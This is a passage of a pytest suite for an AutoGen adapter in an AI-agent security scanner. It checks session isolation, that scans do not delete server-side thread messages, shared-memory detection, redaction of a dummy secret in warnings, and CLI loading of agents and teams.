                        names = {ast.unparse(base).partition("[")[0] for base in node.bases}
                        bases[f"{module}.{node.name}"] = names
        found = {"ChatAgent", "Team", "ChatCompletionContext"}
        while more := {
            short
            for name, over in bases.items()
            if (short := name.rpartition(".")[2]) not in found and over & found
        }:
            found |= more
        known = {f"{cls.__module__}.{cls.__qualname__}" for cls in IN_MEMORY} | IN_MEMORY_EXTENSIONS
        assert known <= bases.keys()
        assert found - {name.rpartition(".")[2] for name in known} == {
            *("ChatAgent", "BaseChatAgent", "Team", "BaseGroupChat", "ChatCompletionContext"),
            *("OpenAIAssistantAgent", "AzureAIAgent"),  # the conversation is on a server
            *("FileSurfer", "MultimodalWebSurfer", "MagenticOne"),  # they save no messages
        }

    @pytest.mark.parametrize("trials", [1, 2])
    @pytest.mark.parametrize(
        "where",
        [
            *("alone", "team", "tool", "own agent", "own agent in a team", "own agent as a tool"),
            *("own agent twice", "own team", "in a list", "made later", "own client"),
        ],
    )
    async def test_no_message_on_a_server_is_deleted(self, where: str, trials: int) -> None:
        """The owner uses the thread of the agent, before the scan and while it runs."""
        server = _Threads()
        server.add("user", "from before")
        client = AsyncOpenAI(api_key="none", base_url="http://threads.test/v1", max_retries=0)
        client._client = httpx.AsyncClient(
            transport=httpx.MockTransport(server.answer), base_url="http://threads.test/v1"
        )
        agent = OpenAIAssistantAgent("helper", "d", client, "m", "Help.", thread_id="owner")

        def team(member: Any) -> RoundRobinGroupChat:
            return RoundRobinGroupChat([member], max_turns=1)

        def boss(member: Any) -> AssistantAgent:
            return AssistantAgent("boss", _Relay(), tools=[AgentTool(member)])

        target = {
            "alone": lambda: agent,
            "team": lambda: team(agent),
            "tool": lambda: boss(agent),
            "own agent": lambda: _Around(agent),
            "own agent in a team": lambda: team(_Around(agent)),
            "own agent as a tool": lambda: boss(_Around(agent)),
            "own agent twice": lambda: _Around(_Around(agent)),
            "own team": lambda: _TeamAround(team(agent)),
            "in a list": lambda: _AroundList([agent]),
            "made later": lambda: _MakesLater(lambda: agent),
            "own client": lambda: _OwnClient(client),
        }[where]()
        adapter = AutoGenAdapter(target)
        results = await scan(adapter, [vector(name, f"{name}1") for name in ATTACKS], trials=trials)
        assert server.deleted == []
        assert server.runs == len(ATTACKS) * trials
        assert [m for m in server.said() if m.startswith("from")] == ["from before", "from during"]
        assert not adapter.isolates_sessions
        for result in results:
            assert result.evidence["conversation"]["shared_session"] == "unknown"

    async def test_a_memory_is_shared_by_all_attacks(self) -> None:
        plain = _agent("plain")
        assert not AutoGenAdapter(RoundRobinGroupChat([plain])).shares_memory
        keeps = AssistantAgent("keeps", StubClient(), memory=[ListMemory()])
        assert AutoGenAdapter(RoundRobinGroupChat([plain, keeps])).shares_memory

    @pytest.mark.parametrize("broken", ["save_state", "load_state"])
    async def test_a_state_that_cannot_be_kept_is_a_warning(
        self, broken: str, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        async def fails(*_: Any) -> None:
            raise LookupError("sk-secret")

        monkeypatch.setattr(UnboundedChatCompletionContext, broken, fails)
        adapter = AutoGenAdapter(_agent("a"))
        results = await scan(adapter, [vector(name, name) for name in ATTACKS], at_once=1)
        lost = [r.vector_id for r in results if r.evidence.get("outcome") == "unmeasured"]
        assert lost == list(ATTACKS[broken == "load_state" :])  # the first one needs no load
        [said] = adapter.scan_warnings
        assert "LookupError" in said and "sk-secret" not in said

    def test_observe_tool_call(self) -> None:
        adapter = AutoGenAdapter(_agent("a"))
        adapter.observe_tool_call("x", {"a": 1}, "out")
        assert adapter._observed_tool_calls == [{"tool": "x", "input": {"a": 1}, "output": "out"}]


@pytest.mark.usefixtures("fake_autogen_ext")
class TestWiring:
    @pytest.mark.parametrize("command", ["scan", "discover"])
    def test_choice_offered(self, command: str) -> None:
        param = next(p for p in cli.commands[command].params if p.name == "framework")
        assert "autogen" in param.type.choices  # type: ignore[attr-defined]

    def test_loads_example_team(self) -> None:
        adapter = load_agent_adapter("autogen", str(EXAMPLE))
        assert isinstance(adapter, AutoGenAdapter)
        assert isinstance(adapter.target, RoundRobinGroupChat)

    def test_falls_back_to_agent(self, tmp_path: Path) -> None:
        path = tmp_path / "single.py"
        path.write_text(
            "from autogen_agentchat.agents import UserProxyAgent\nagent = UserProxyAgent('u')\n"
        )
        adapter = load_agent_adapter("autogen", str(path))
        assert isinstance(adapter.target, UserProxyAgent)

    def test_team_preferred_over_agent(self, tmp_path: Path) -> None:
        path = tmp_path / "both.py"
        path.write_text(
            "from autogen_agentchat.agents import UserProxyAgent\n"
            "from autogen_agentchat.teams import RoundRobinGroupChat\n"
            "agent = UserProxyAgent('u')\n"
            "team = RoundRobinGroupChat([agent])\n"
        )
        adapter = load_agent_adapter("autogen", str(path))
        assert isinstance(adapter.target, RoundRobinGroupChat)

    def test_neither_name_defined(self, tmp_path: Path) -> None:
        path = tmp_path / "empty.py"
        path.write_text("crew = 1\n")
        with pytest.raises(ValueError, match="'team' or 'agent' not found"):
            load_agent_adapter("autogen", str(path))

    def test_discover_example(self) -> None:
        result = CliRunner().invoke(cli, ["discover", "--framework", "autogen", str(EXAMPLE)])
        assert result.exit_code == 0, result.output
        assert "tool_write_file" in result.output
        assert "tool_execute_code" in result.output

    def test_missing_package_names_extra(self, monkeypatch: pytest.MonkeyPatch) -> None:
        monkeypatch.setitem(sys.modules, "ziran.infrastructure.adapters.autogen_adapter", None)
        with pytest.raises(ImportError, match="uv sync --extra autogen"):
            load_agent_adapter("autogen", str(EXAMPLE))
